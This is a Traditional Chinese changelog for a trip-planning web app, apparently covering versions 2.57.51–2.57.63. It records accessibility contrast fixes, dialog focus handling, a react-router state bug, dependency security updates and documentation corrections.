- **定案：收藏走 W12（跳確認、無 undo、不提供 restore），維持已 ship 的行為（owner 2026-07-26）**。v2.57.60 盤點時發現 `macos-hig-crud-spec` 的「移除收藏可還原」與 W12 直接衝突且提案早 6 天；三處紅字標記現改寫為定案敘述 —— `DESIGN.md` 的「可復原 → 直接執行 + undo」那一列標明**目前零 call-site**（為將來預留），收藏歸「不可逆 → Alert」；crud-spec 的 Scenario「移除收藏」改寫為「收藏不適用本 Requirement」。

### Added
- **三條守衛鎖住 #1166 定案後的現行行為**（`tests/unit/operation-shell.test.tsx`）：焦點在文字欄位時 Escape 不關面板／面板不對 Tab 做 focus trap／面板掛載時不鎖 body。**這三條就是「不接」的理由本身** —— 它們是 `OperationShell` 比引擎多、或刻意與引擎相反的地方。若哪天有人「順手接進引擎」，會被這三條擋下來，而不是等使用者回報資料被丟掉。三條都做過 mutation 實測。

### Removed
- **#1165（收藏刪除接上復原）關為 superseded**。它本文寫「按下呼叫**既有的**後端復原端點」、「後端其實**早就有**復原端點，前端從來沒接上」—— 那個端點在建票**前一天**（2026-07-24）就被 W12 刪除了（commit `206594b9`，驗收條件明列「無 restore 路徑殘留」），票在描述 W12 之前的狀態。
- **#1164（通知訊息支援動作按鈕）標為暫緩**：它自述唯一目的是「#1165 要用的能力」，該消費者消失後屬 YAGNI。留言記下已查證的實作面（`ToastItem` 在 `src/lib/toastBus.ts`、`showToast` 是位置參數且有 68 個呼叫點、樣式在 `css/tokens.css`、守衛 seam 現成）供將來接手。
- **動詞條款另開 #1187**（純文案 XS）：「收藏 MUST 用『移除』而非『刪除』」講的是不銷毀底層資料，**與 undo 裁決無關**，兩者並存不矛盾 —— 收藏確實不銷毀 POI（文案該用「移除」），同時在使用者可見層面確實不可復原（照舊跳確認）。

## [2.57.63] - 2026-07-26

### Fixed
- **桌機換景點面板切換來源分頁後，「‹ 返回上一層」不再消失（#1162）**：從編輯景點頁進「變更景點」時帶著堆疊層級（`state.depth = 2`），所以有 ‹ 可以回去。但一按「收藏」或「自訂」分頁，‹ 當場消失、只剩「✕ 整個關閉」，使用者被丟回行程詳情、回不到編輯景點頁。
- **根因不在我方 code 的顯眼處，在 react-router 的 setter 語意**：`useSearchParams` 的 setter 只做 `navigate('?' + params, opts)`，而 router 內部 `createLocation(current, path, opts?.state, …)` 的 state **只取 `opts.state`、不與現有 `location.state` 合併**（對照 react-router 7.18.1 原始碼確認）。所以 `setSearchParams(next, { replace: true })` 產生的新 location 其 `state === null` → `depth` 落回預設 1 → `OperationShell` 的 `showBack` 轉 false。同一路由不會 unmount，`useLocation()` re-render，所以症狀是「按下去當場不見」。
- **修在共用 hook 而不是逐一補 `state:`**：新增 `src/hooks/useStackSearchParams`，setter 會把 `depth` / `opStacked` 帶到新 location。**刻意只帶白名單兩個 key 而非整包 state** —— 整包帶會把 `scrollAnchor` 之類的一次性欄位一起複製過去，讓「回到上次位置」在切分頁後重新觸發。三個面板頁（換景點／加景點／新增景點）統一改走它。
- **順手補一個同症狀、不同成因的漏洞**：`AddEntryPage` 的「選來源」push 進換景點面板時**完全沒帶 `depth`**（`EditEntryPage` 的三個同型 push 都有帶），所以桌機一進去就沒有 ‹、不必切分頁就已經退化。一行補齊。

### Added
- **兩支互補的守衛，因為這個坑有兩個成因**：行為測試（jsdom，真 react-router）鎖「切分頁後 ‹ 還在」；**類級 source-grep 守衛**鎖「用 `OperationShell` 的頁面不得直接用 `useSearchParams` setter」＋「push 進更深一層時必須帶 `depth`」。行為測試擋不到還不存在的呼叫點 —— 今天 `AddStopPage`／`AddEntryPage` 是 latent，只要哪天有人 push 時帶了 depth，同一個 bug 就復活。
- **e2e（chromium 1440×900）**：三件事只有真瀏覽器同時成立 —— `inStack` 由 `useMediaQuery('(min-width:1024px)')` 算出、`depth=2` 來自 `EditEntryPage` 的真 push、查詢字串更新走真 history。斷言前先驗 URL 真的變了（`tab=favorites`），否則「‹ 還在」可能只是「什麼都沒發生」。
- 行為測試**刻意另開新檔而不是加進既有的 `change-poi-page.test.tsx`**：那支在頂層 `vi.mock('react-router-dom')`，而 `useSearchParams` 的 setter 內部就是呼叫 `useNavigate()` —— 在那支檔案裡 URL 與 `location.state` 根本不會變動，任何關於本 bug 的斷言都會**假綠**。
## [2.57.62] - 2026-07-26

### Fixed
- **daily-check 揪出 production 相依 `brace-expansion@5.0.7` 高風險 DoS 漏洞（GHSA-mh99-v99m-4gvg），`npm audit fix` 清掉**：非 major 修補版本直接吃，`package.json` 未動、只有 `package-lock.json` 重新解析（含連帶的 wrangler/miniflare/sharp 工具鏈依賴 dedup）。Typecheck + unit(4225) + API(1139) 全過。
- **`react-router`/`react-router-dom` 的 CSRF 漏洞（GHSA-qwww-vcr4-c8h2）查證後暫不處理**：advisory 明寫「僅影響 unstable RSC APIs」，`grep -rn "unstable_.*RSC\|react-router/rsc"` 全 codebase 零命中；且 patched 版本 `react-router-dom@8.3.0` 尚未發布（`react-router` core 已有 8.3.0，DOM binding 還沒跟上），目前無可升級路徑。

## [2.57.60] - 2026-07-25

### Docs
- **桌機 CRUD 互動規範寫進 `DESIGN.md`（openspec change `macos-hig-crud-spec`，純文件零 code）**：新增「Desktop CRUD Interaction (macOS HIG)」段 —— 動詞語意（新增/加入/移除/刪除，收藏 MUST 用「移除」不用「刪除」）、可復原 vs 不可逆的判準、破壞性按鈕與 Alert 排列（預設按鈕只能做安全動作）、macOS 動作入口（不用 FAB／hamburger／滑動手勢）。這是 #1150 母票指名由該 change 擁有的規範本體，此前 0/12 未動。
- **三處交集已明文對齊，不是各寫一套**：§Modal Dialogs 的 Surface 對應表把「刪除」拆成「不可逆 → ConfirmModal」與「單筆可復原 → 直接執行 + undo toast」兩軌；§Error & Status Messaging 的「Toast 只用於低風險通知」補上第二角色（可復原操作的 undo），並寫明界線 —— **錯誤不進 toast，成功但可反悔才進，且必須帶動作按鈕**。
- **`MapFabs` 不是 FAB 條款的違規，已寫進規範**：那兩顆是地圖檢視控制（重新定位／定位我），不是 CRUD 入口。不寫清楚的話下一個做稽核的人會來「修」它。

### Fixed
- **`DESIGN.md` 有一條敘述停在修正前、而且方向與規範相反，一併更正**：`### ConfirmModal` 寫「**Confirm button 自動 focus**（keyboard user 直接 Enter）」，但 code 早已改成 focus 取消鈕（#1150 的 P1-1，`initialFocusRef: cancelRef`），且新規範明文要求「預設按鈕 MUST 只執行安全動作」。照舊文件寫新元件會做出「Enter 直接刪除」的東西。

### Changed
- 🔴 **盤點發現本 change 的「移除收藏可還原」規範已被 W12 推翻，已標記為待 owner 裁決、未當成生效規範寫入**：W12 刪除政策（**2026-07-24 已 ship**，v2.57.21 / PR #1123）裁定「收藏取消同確認、**無 undo**、**不提供 restore**」並在同一個 commit 刪除了 `functions/api/poi-favorites/[id]/restore.ts` 與 `UNDO_EXPIRED`，驗收條件是「無 restore 路徑殘留」。本 change 是 **2026-07-18** 的提案 —— **時間在前，所以是 W12 推翻它**（後端規格 `docs/backend-tasks/2026-07-18-poi-favorites-undo-restore-api.md` 首行早已自帶 SUPERSEDED banner 指向 W12，只是本 change 的 spec 沒同步）。`DESIGN.md`、change 的 `design.md`、spec 三處都加了紅字標記，並明寫「裁決前收藏的實作以 W12 為準（現況即是）」。
- **下游影響已記錄**：#1164（通知訊息支援動作按鈕）與 #1165（收藏刪除接上復原）都建立在本 change 未被推翻的假設上。#1165 本文寫「按下呼叫**既有的**後端復原端點」、「後端其實**早就有**復原端點」—— 那個端點 2026-07-24 已刪除，票在描述 W12 之前的狀態。兩票待裁決後才動。
- **`design.md` 附錄的現況對齊盤點填完了（5+1 列，實查）**：刪除單一景點 ⬜（走 ConfirmModal、無 undo，但 #1150 明列其復原為獨立取捨、不修）／移除收藏 🔴（文案用「刪除」、會跳確認、無還原入口；soft-delete 已實作但 restore 端點已被 W12 刪除；`POST` 雖會 reactivate 保留原 id，註解明載那是「新的一次收藏」會覆寫 note 與收藏時間，**語意上不是還原**）／刪除整趟行程 🟡（紅色非預設 + 動詞都對，差標題與按鈕的對象名稱）／批次刪除 🟡（入口對，多選用 checkbox 而非 `⌘`／`⇧`）／單筆動作入口 ⬜（hover 列尾與 ⋯ menu 都有，**右鍵 contextual menu 與 `Delete` 鍵完全沒有**，`grep onContextMenu src/` 零命中）。待對齊項的歸屬也寫明了 —— 右鍵選單與 `Delete` 鍵需要 #1150 已標為前置且尚不存在的全域快捷鍵註冊機制，屬另開票。

## [2.57.59] - 2026-07-25

### Added
- **root tab 與 Day tab 的鍵盤焦點指示補上守衛（#1159）**：`tests/e2e/tab-focus-visible.spec.js` 用**真瀏覽器、真鍵盤**驗兩者聚焦時有可見焦點指示。斷言方式依票的要求是「computed style 有非 none 的 outline 或 box-shadow」，**不斷言 class 名稱** —— class 改名不該讓守衛紅，指示消失才該紅。Day tab 那支還按了真的 ArrowRight，證明 roving 搬焦點後新項目也有指示。
- 兩支都做過 mutation 實測：加一條覆寫把 `outline` 與 `box-shadow` 都 `none !important` → **5 支全紅**（3 project × 2 場景，扣掉桌機跳過的那支），訊息精確回報 `hasIndicator: false`。

### Changed
- **票的前提兩處都不成立，查證後沒有改 CSS（#1159）**：
  - 票說 root tab「目前完全沒有這條規則」—— 元件自己的 `SCOPED_STYLES` 確實沒有，但 `css/tokens.css` 的**全域** `a:focus-visible`（#1158 建立）已經涵蓋。實測未聚焦 `box-shadow: none`、鍵盤聚焦後 `rgb(169,122,74) 0 0 0 2px`（正是 `--shadow-ring`）、`matches(':focus-visible') === true`。**截圖確認 ring 清楚可見、沒有被祖先的 `overflow` 裁掉。**
  - Day tab 的 `.tp-map-day-tab:focus-visible` 存在且**roving 運作正常**（`overview → day 1`，`useDayStripNav` 的 `requestAnimationFrame` 搬焦點有效）。票的坑 1 擔心的「焦點框沒跟著移動」沒有發生。
- 也就是說本票的產出是**守衛本身**，不是修正 —— 它把兩個原本沒人看著的行為鎖住了。

### Fixed
- **實測時發現一個票沒預料到的殘留缺口，已拆成 #1182**：`--shadow-ring` 是 `0 0 0 2px var(--color-accent)`，在淺底上 3.71:1 沒問題，但**落在 `--color-accent-fill` 實心底（active 態膠囊）上只有 1.46:1**（WCAG 2.4.11 焦點外觀建議 3:1）。Day tab 的 roving 會讓 arrow 過去的那一顆**同時變成 active**，所以鍵盤使用者用 arrow 移動時焦點框永遠落在那一格。修法需要決定 token 方向（另開 ring-on-fill／雙層 ring／offset 隔開），會動 `DESIGN.md`，故不在本票處理。#1182 附三個候選方向與受影響元件盤點。

## [2.57.58] - 2026-07-25

### Fixed
- **分享連結面板與交通方式對話框宣告了「我是 modal」卻讓 Tab 跑出去（#1161）**：兩者都掛 `aria-modal="true"`，但都是手刻覆蓋層、沒接共用 sheet 引擎 —— Tab 會跑到對話框外碰到底下被遮住的內容。**宣告 modal 卻沒有 focus trap 就是騙輔助技術。** 兩者接上引擎後一次拿到：Tab 焦點陷阱、**巢狀時只有最上層回應的 Escape**、IME 組字中的 Escape 不誤關、body scroll lock、開啟時的初始焦點。
- **順帶移除兩份手刻的 Escape listener**：它們沒有「最上層才回應」的判斷，巢狀時內層開了確認對話框，一次 Escape 會把兩層一起關掉；也沒有 IME 組字保護（中文輸入中按 Escape 應該是取消組字，不是關對話框）。
- **交通方式對話框的初始焦點改由引擎處理**：原本元件自己在 effect 裡 `focus()` 第一個方式晶片，接上引擎後兩者會打架 —— 引擎的 `requestAnimationFrame` 晚一步執行，會把焦點從晶片搬到 panel 上。改成 effect 只「記下」目標、交給引擎 focus。

### Removed
- **交通方式對話框的假拖曳把手（#1161）**：那是一條純裝飾的膠囊，**沒有綁任何觸控事件**。這個對話框是固定高度的覆蓋層、畫不出可拖曳的行為，卻畫了一個看起來可拖的把手 —— 使用者會一直嘗試一個不存在的手勢。依「誠實介面」原則直接刪視覺元素，**不新增手勢**（守衛連 `onTouchStart`／`onPointerDown` 一起鎖，防有人日後「順手補上手勢」）。原本只在 <760px 顯示，桌機本來就看不到，所以只影響手機寬度的渲染。

### Added
- **`tests/unit/dialog-focus-trap.test.tsx` 分兩層守**，因為兩層會壞的方式不同：**引擎層**驗 Tab／Shift+Tab 真的在 panel 內繞回、且中間位置不被攔（trap 只在邊界接手，攔太多會弄壞原生 Tab 順序）；**接線層**驗兩個元件確實掛上 `panelRef` 與 `onKeyDown`（引擎再對，沒接上就沒用，而「有沒有接上」正是本票要修的東西），並鎖住手刻 Escape 已移除。
- focus trap 用 jsdom 驗是合理的 —— 它是純 JS（攔 Tab + `preventDefault` + `focus()`）。**這跟 #1160 的焦點「還原」不同**：那個依賴瀏覽器原生行為，只能在真瀏覽器驗，所以那票用的是 e2e。

## [2.57.57] - 2026-07-25

### Fixed
- **關掉對話框後，鍵盤焦點會回到剛才那個按鈕了（#1160）**：原本關閉後焦點掉回文件頂端，鍵盤使用者得從頭 Tab 一遍才能回到原位。sheet 引擎（`useSheetBehavior`）本來就有焦點還原機制，但要呼叫方明確傳 `restorePreviousFocus` 或 `triggerRef` 才會啟動 —— 而三個共用對話框（確認／輸入／衝突，共 **26 處** JSX 使用）**都只傳了 `initialFocusRef`**，兩個都沒傳，於是全部落在「什麼都不做」那一格。**改引擎的預設值一次修好全部呼叫點**，比逐一改 26 個呼叫點的變更面小得多。
- **既有兩條明確路徑的行為完全不變**：`restorePreviousFocus` 仍還原 activeElement 快照、`triggerRef` 仍聚焦指定元素（且優先於快照 —— 有些觸發元件關閉後會重繪，指名 ref 比記快照可靠）。新邏輯只補「兩者都沒傳」的 fallback。
- **順帶處理觸發元素在對話框開啟期間消失的情況**：刪除流程關閉對話框時，觸發它的那一列常常已經連帶不見了。對已從 DOM 移除的元素呼叫 `focus()` 不會報錯，但會把焦點掉到 `<body>` —— 跟什麼都不做同樣糟。加 `isConnected` 檢查讓它安靜跳過，由瀏覽器保留當前焦點。

### Added
- **`tests/e2e/dialog-focus-restore.spec.js` —— 真瀏覽器、真鍵盤**（票的完成判準要求手動操作一次刪除流程確認；這是那個手動步驟的可重複版）。刻意**全程用 Tab／Enter／Escape 不用滑鼠點擊**：滑鼠點擊本身就會把焦點放到被點的元素上，等於幫測試作弊 —— 焦點「回到」觸發元素可能只是因為剛才點過它。
- 單元測試（jsdom）另補兩例：正常還原、以及觸發元素在開啟期間被移除時不 throw。**但焦點還原這種行為單靠 jsdom 不算驗過** —— 它的焦點模型是簡化版，不實作「元素移除後焦點掉到 body」也沒有真正的 Tab 順序，所以 e2e 那支才是主證據。

### Changed
- **`useSheetBehavior` 的 `restorePreviousFocus` 語意變了**：它不再是「還原行為的開關」，只是「明確指定走快照這條路」。沒傳它也沒傳 `triggerRef` 時，引擎預設就會還原。option 的文件註解已同步更正，避免後人以為不傳就沒有還原。

## [2.57.56] - 2026-07-25

### Added
- **Day palette 補上「文字用」深階 `--day-text-1..10`（#1168，owner 2026-07-25 拍板）**：那 10 色是 Tailwind -500，本來就是給填色／描邊的飽和色，當淺底上的文字 **10 色全部不達 AA**（實測疊頁面底：lime 1.92:1、amber 2.08:1、…、violet 4.11:1，門檻 4.5）。各補一顆文字專用深變體，關係同 `--color-accent-text` 之於 `--color-accent`。**polyline 與 entry card 的 num 圓框仍用原飽和色** —— 分色而非整組換掉，每天一個顏色的辨識性完整保留。
- **深色模式各自算一套**：深色底方向相反要更淺，實測**原色有 9/10 本來就達標**（lime 8.61 … rose 4.63），只有 violet 4.02 真不足。所以深色多數維持原值（保住與 polyline 的一致性），只把 rose／violet／fuchsia 三顆往白插值。**取值刻意抓 ≥5.0 而非門檻 4.5** —— 貼線的值在底色微調時會靜默掉下去，比照既有 accent-text（5.35）的餘裕。
- **`tests/unit/day-palette-text.test.ts` 守衛**：驗 token 值本身的對比（淺／深／列印三種底）、`dayTextColor()` 的輪替與 fallback 跟 `dayColor()` 同步、**回傳必須是 token 引用不是 hex**（回 hex 會鎖死一套主題），以及「飽和原色當文字確實不達標」這個**前提本身**（色盤哪天換了、原色自己達標了，這支會轉紅提醒回來重評，而不是默默留著多餘機制）。
- **地圖頁整頁納入 e2e axe 掃描清單**（票的完成判準）。此前只能掃 trip switcher 下拉子樹。

### Fixed
- **地圖 day 膠囊 eyebrow 的對比不是挑錯 token，是用 `opacity` 當視覺層級（#1168）**：`opacity: 0.7` 把繼承來的 `--color-muted` 稀釋成 **3.25:1**（10px/700 屬一般文字、門檻 4.5）。**移除即修好** —— `.tp-map-day-tab` base 本來就是 `--color-muted`（4.83:1），active 時繼承 `--color-accent-foreground`。而 `DESIGN.md` 對 day tab 的措辭正是「idle eyebrow muted、active 實心 accent-fill + accent-foreground」，**也就是 code 原本不符 SoT**。沒有用加深前景色去補（那會讓 active 態過深）：opacity 對狀態辨識本來就多餘，active 已經同時換了 `color` 與 `background`。守衛連 `.is-active` 那條也一起鎖，防有人把 opacity 加回來。
- **地圖頁整頁掃描時冒出一個票上沒預料到的 critical 違規，一併修掉**：entry card 是 `<button role="listitem" aria-pressed>`，父容器是 `role="list"` 所以掛了 `listitem`，但那覆蓋掉 `<button>` 的隱含 role，而 `aria-pressed` 只允許用在 button → axe 判 `aria-allowed-attr` **critical**（4 個節點）。改用 `aria-current`：它是**全域** ARIA 屬性、任何 role 都合法，而且語意更貼切 —— 這些卡是「清單中的當前項」，不是可反覆按下放開的 toggle。沒有改成 `<div role="listitem"><button>` 包一層：那會讓 wrapper 變成 flex child，`flex: 0 0 220px` 與 scroll-snap 都要搬。同 commit 更新 3 處綁著 `aria-pressed` 的測試斷言。
- **`src/lib/dayPalette.ts` 的檔頭與 `DESIGN.md` 矛盾，已更正**：它寫「Used exclusively for map polyline strokeColor. Does NOT apply to UI chrome」，但 `DESIGN.md`（SoT）明文授權 entry card 的 num／eyebrow 使用。照著檔頭讀會以為現行用法違規。

## [2.57.55] - 2026-07-25

### Fixed
- **TitleBar 動作按鈕 hover 時的文字終於看得清楚，而且深淺兩色系都修（#1169）**：`.tp-titlebar-action:hover` 用品牌柔褐當文字色疊在同色系 hover tint 上，label 是 16px/600 屬一般文字、門檻 4.5，實測 **light 3.27:1、dark 3.82:1 都不達標**（票上只提了淺色）。依 #1156 的通則改走 `--color-accent-text-on-tonal` → light **5.81:1**、dark **5.11:1**。這是**共用 chrome** —— 這個 class 出現在每個有動作按鈕的 TitleBar 上，不是某一頁的問題。
- **票上叫我「不要順手改」的那條規則，前提查證後不成立，也修了**：`.tp-titlebar-back:hover` 被判定為「只有 `aria-label` 的 SVG、沒有可見文字、非文字門檻 3:1 已達標」。**但 `.tp-titlebar-back--labeled` 是同一個元素的 modifier、會顯示可見的「‹ <label>」文字**（`TitleBar.tsx` 依 `backLabelVisible` 掛上，`/privacy` 與 `/explore` 在用），callout 16px + 600 屬一般文字。它非 hover 時是 `--color-accent-deep`（4.78:1 達標），一 hover 就被這條蓋掉、掉到 3.27:1。mutation 實測證實：把色改回去，axe 就在 `.tp-titlebar-back-label` 回報 3.27 —— 是真違規。

### Added
- **兩支會真的 hover 的守衛（#1169）**：既有的 axe 掃描對 `/trips`、`/favorites`、`/account` 全綠，**只是因為沒有任何一支測試去 hover** —— 正是 #1150 要收的那類「綠著但沒在守」。新增 titlebar 動作按鈕與帶文字返回鈕各一支 hover 場景，用真滑鼠（`page.hover()`，加 class 模擬不會觸發偽類）。兩支都做過 mutation 實測：把顏色改回 `--color-accent` 各自轉紅並回報 3.27:1。
- 兩支都**只在桌機 project 跑**（`.tp-titlebar-action-label` 與 back label 在 ≤760px 是 `display: none`，手機上節點不存在），並各自硬斷言「要守的節點確實存在」，避免節點消失時靜默通過。等待都設 200ms 超過 `transition: color 150ms` —— 過渡期間 `getComputedStyle` 回的是插值，太早取樣會量到假綠（#1156 在 hover 卡那支學到的）。
- 動作按鈕那支的掃描範圍縮到 `.tp-titlebar` 子樹：樣本頁 `/settings/sessions` 其餘部分還有「目前」pill 的語意色違規（2.35:1，追蹤於 #1176），整頁掃會為了別的原因紅、把這支的訊號蓋掉。那個違規已由同檔「登入工作階段頁」那支的指紋斷言鎖住，縮範圍不會失去守備。

## [2.57.54] - 2026-07-25

### Fixed
- **信箱驗證等候頁與登入工作階段頁的柔褐文字終於看得清楚（#1157）**：三處直接用品牌柔褐當文字色，在自家淺底上不到 WCAG AA 的 4.5:1 —— 驗證頁的說明橫幅（3.24:1）、驗證頁的「改用其他信箱」連結（3.65:1）、工作階段頁的說明橫幅（3.24:1）。依 #1156 立在 `DESIGN.md` §Color Approach 的通則挑深變體：底是同色系淡底用 `--color-accent-text-on-tonal`（**5.76:1**），底是頁面色用 `--color-accent-text`（**5.35:1**）。
- **驗證頁的裝飾信封圖示刻意不改**，並在原地寫下例外成立的兩個前提（svg 仍是 `aria-hidden`、對比仍 ≥3:1）。它是 `aria-hidden` 的純裝飾、旁邊就有標題與說明承載語意，依 WCAG 1.4.11 門檻是 3:1 而非 4.5，實測 3.24:1 已達標。沿用 #1156 對兩個柔褐裝飾圖示的同一取捨 —— **不留註解的話下一個人會來「修」它**。

### Removed
- **三處死碼一併刪掉（#1157）**：`LoginPage.tsx` 與 `ResetPasswordPage.tsx` 各有一份 `.tp-banner-info` 規則但**沒有任何對應 JSX**（前者只用 `-success`／`-warning`／`-error`，後者只用 `-error`），全 codebase 唯一真的 render 這個 class 的是 `SessionsPage.tsx`。這些 `SCOPED_STYLES` 注入的是**全域** `<style>`，同名規則的複製品會讓下次修對比時漏改一份。另外 `css/tokens.css` 的 `.tp-titlebar-trip-row-check` 低特異性 `color: var(--color-accent)` 也是死碼 —— checkmark 只在 `{active && …}` 時 render，永遠被下一行 `.is-active` 的宣告蓋過，留著會讓人誤以為非 active 也有 check。

### Changed
- **#1157 原本列的三處裡有一處是 no-op，已在票上更正**：地圖頁 trip switcher 選中列的文字色早在 PR #1078 就換成深變體（4.74:1，達標），#1155 的掃描已證實。該 call-site 沒有事情要做。
- **工作階段頁還剩一個違規，但不屬本票、也不能用同一招修 —— 拆成 #1176**：「目前」pill 是 `--color-success` 疊 `--color-success-bg`（12% alpha）再疊父層 `--color-accent-subtle`，合成後只有 **2.35:1**。它不是柔褐誤用，#1156 的通則管不到；而且**既有的 `--color-success-deep`（`#07795C`）在這個底上也只有 4.12:1，仍不到 4.5**（pill 是 11px/700，不算 large text，門檻就是 4.5）。要修得先決定「加更深的變體」還是「改掉半透明底」，而那會動到 `DESIGN.md`（UI/UX SoT，須先討論）。實查同樣的「語意色底 + 同族語意色文字」配對**全 codebase 有 13 處**，且 `danger`／`error`／`info` 連 `-deep` 變體都沒有 —— 整包收在 #1176，含逐處清單與深淺兩色系的實測數字。`a11y-axe.spec.js` 保留該處的正面指紋斷言，#1176 修好時會因指紋不符轉紅提醒收尾。

## [2.57.53] - 2026-07-25

### Docs
- **README 的手機／桌機資訊架構終於跟實作一致了（#1171）**：README 寫「手機 sticky bottom nav **5-tab**：聊天 / 行程 / 地圖 / 收藏 / 帳號」，實際是 **4-tab、帳號早已移出 tab slot**（改成 header 右上圓圈 → 覆蓋當前頁的 Account sheet，Apple HIG 合規 effort 的 W1）。`CLAUDE.md`／`CONTEXT.md`／`DESIGN.md` 三處都已是 4-tab，只有 README 停在改版前 —— 而 README 是新進者與 LLM 讀專案的第一份文件，IA 這種結構性描述寫錯會讓人（含 agent）以為要維護一個不存在的 tab slot。
- **順帶發現桌機那行也錯，一起修**（票上只列了手機那行）：README 說桌機 sidebar nav 是「聊天 / 行程 / 地圖 / 收藏，**未登入加「登入」**」。實際查 `DesktopSidebar.tsx` 的 nav 是直接 map `PRIMARY_NAV_ITEMS`、**恰好 4 項且沒有任何條件式「登入」項**；未登入顯示的是左下獨立的「未登入」chip，不是 nav 項目。
- **加一行指出 IA 的單一來源**：`src/components/shell/navItems.ts` 的 `PRIMARY_NAV_ITEMS` 是這 4 個 tab 的 SoT，手機 `GlobalBottomNav` 與桌機 `DesktopSidebar` 共讀它。寫明「改 IA 從這裡改」，讓下一個人不必再從兩份實作反推。
- **三處寫死的測試數字改成可重算的口徑 + 日期快照（#1172）**：`CONTRIBUTING.md` 的「~4s，跑 409+ tests」與 `tests/README.md` 的「137 source-grep test / 44% / 83 個跑在 jsdom / 271 unit test」全都過時。**刻意不換成新的絕對數字** —— 那三個月後會再爛一次。改為：數量指向 `npm test` 自己的輸出；比例附上可重算的統計口徑（分母、「source-grep」與「純 source-grep」各自的判定條件）＋ 2026-07-25 快照（478 檔中 source-grep 237＝50%、純的 219＝46%）。
- **`npm test` 的耗時從「~4s」更正為實測 80–90 秒**，並寫明原因（`--maxWorkers=2` 限流，每個 worker 都要各建 Miniflare D1 跑 90+ migration）與根本解的位置（`TODOS.md` 那條 P3）。原本的「~4s」會讓新進者以為跑測試沒成本。

### Fixed
- **`tests/README.md` 有一項 deferred refactor 其實早就做完了，但文件仍列為待辦**（超出 #1172 的範圍，一併更正）：「vitest workspace split (.ts vs .tsx)」在 `vitest.config.js` 已實作為 `projects: [unit-dom, unit-node]`（`*.test.ts` 走 `environment: 'node'`、不載 jsdom 與 polyfill）。同檔下方「`environment: 'jsdom'` — 全 unit test 預設 jsdom（待 workspace split）」的敘述也因此錯了。兩處都改為記錄現況，並補上一句實務地雷：**改測試檔副檔名會連帶換掉它的執行環境**。殘留部分誠實標明：實測仍有 20 支「純 source-grep 卻跑在 jsdom」（因為副檔名是 `.tsx`／`.js`），屬小額整理而非原本估的大型 refactor。
- **`clearMocks`／`restoreMocks` 那條的敘述改成講結論**：原文「271 unit test 略 afterEach 仍 safe」把一個會腐爛的數字當成論據；實際結論與數量無關 —— 自動 reset 讓**整套** unit test 都可以省略 `afterEach`。

## [2.57.52] - 2026-07-25

### Added
- **無障礙掃描擴大到三個一直沒被看過的畫面（#1155）**：信箱驗證等候頁（`/signup/check-email`，公開路由不需登入 mock）、登入工作階段頁（`/settings/sessions`）、以及地圖頁的行程切換下拉（掃描範圍縮到該下拉子樹）。前兩支**確認目前是紅的**（驗證頁 3.24:1／3.65:1、工作階段頁 3.24:1／2.35:1），由 #1157 修；第三支是綠的 —— 順便查明 **#1157 原本列的三處裡有一處前提已過期**：地圖切換下拉的文字色早在 PR #1078 就換成深變體了，那張票在這個 call-site 上沒有事情要做（已回寫到 issue 留言）。工作階段頁還多抓到一個**不是柔褐**的違規（`--color-success` 疊半透明綠底合成後只有 2.35:1），語意色沒有現成深變體，修法與柔褐那條不同。
- **地圖那支加了 negative control**：它是本檔唯一一開始就綠的守衛，若不證明它抓得到東西，「綠」等於沒有資訊 —— 注入品牌柔褐當文字色後必須轉紅，才算它真的在守。

### Changed
- **不再用 `test.fail()` 標記已知違規，改成正面斷言違規指紋清單（#1155）**：`test.fail()` 會把 route 改名、testid 消失、mock 漂移造成的 timeout 也一律判成「如預期失敗」→ 綠燈，**守衛壞掉與守衛正在守就分不出來**。那正是 #1150 這批工作要消滅的東西，不該在收網的過程裡再種一次。改為明列「目前確實紅在這幾處」，修好了會因為指紋不符而報錯。
- **掃描 + 印明細 + 斷言收斂成 `expectNoSeriousCritical` helper**，全檔 7 處不再各抄一份。

### Fixed
- **「排除第三方 widget」從來沒生效過（#1155 順帶修）**：`exclude` 一直被放在 `axe.run()` 的第二個參數（`RunOptions`），但 axe 的 `RunOptions` 沒有這個欄位 —— 它屬於 `ContextObject`。移到 context 參數。也就是說地圖 canvas 等第三方 markup 一直都被掃進來。

## [2.57.51] - 2026-07-25

### Fixed
- **行程一覽頁三處文字在淺底上看得清楚了（#1156）**：分類 tab 的選中計數徽章、「新增行程」卡滑鼠移入後的文字、以及「已封存」分類沒有結果時的「回到全部」按鈕，都直接用品牌柔褐當文字色，在自家淺底上只有 3.24–3.65:1，低於 WCAG AA 要求的 4.5:1。改成依底色挑深變體：底是同色系淡底用 `--color-accent-text-on-tonal`（5.76:1），底是頁面色用 `--color-accent-text`（5.35:1）。**兩個裝飾圖示刻意不改** —— 它們是 `aria-hidden` 的純裝飾、旁邊已有文字標籤，依 WCAG 1.4.11 門檻是 3:1 而非 4.5:1，實測 3.24:1 已達標，硬套深色會在淺圓底上過深、與同頁其他圖示不協調。

### Added
- **補上自動化守衛擋住同一個錯誤再犯（#1156）**：這三處的其中一處，既有的端對端無障礙掃描**結構性看不到** —— 掃描工具對「內容恰好一個字元」的元素一律降級成 incomplete，而分類計數在行程數 ≤9 時就是單一數字。也就是說那個綠燈會隨測試資料量飄。新增一支單元守衛直接檢查頁面樣式的來源，涵蓋別名 token、帶 fallback 的寫法、硬編碼色碼與行內樣式；並鎖住「裝飾圖示例外」所依賴的兩個前提（`aria-hidden` 仍在、對比仍達 3:1），前提垮掉會立刻報錯而不是靜默放行。設計 token 層另補上文字色對第三層表面／hover 底、以及邊框對三種底色的對比斷言，深淺兩色系對稱。

### Changed
- **`DESIGN.md` 立下「品牌柔褐不得當文字色」通則（#1156）**：文字要照底色挑深變體，唯一例外是 `aria-hidden` 的純裝飾圖示與邊框（走 3:1）。同時清掉文件內六處與這條規則互相矛盾的舊敘述（色票表、§Color Approach 散文與類型標籤、§Buttons ghost button、§TitleBar 子頁返回、§Compact Bottom Nav、§Desktop Sidebar、§AI Health Check），以免後人照著文件再造一次同樣的問題。規則另附遷移狀態：對新程式碼一律生效，既有 call-site 逐頁收斂中（尚有 28 檔 57 處，追蹤於 #1157／#1168／#1169），並誠實標明目前沒有全庫執法者、Tailwind utility 與列印模式兩條路徑不在守備範圍。
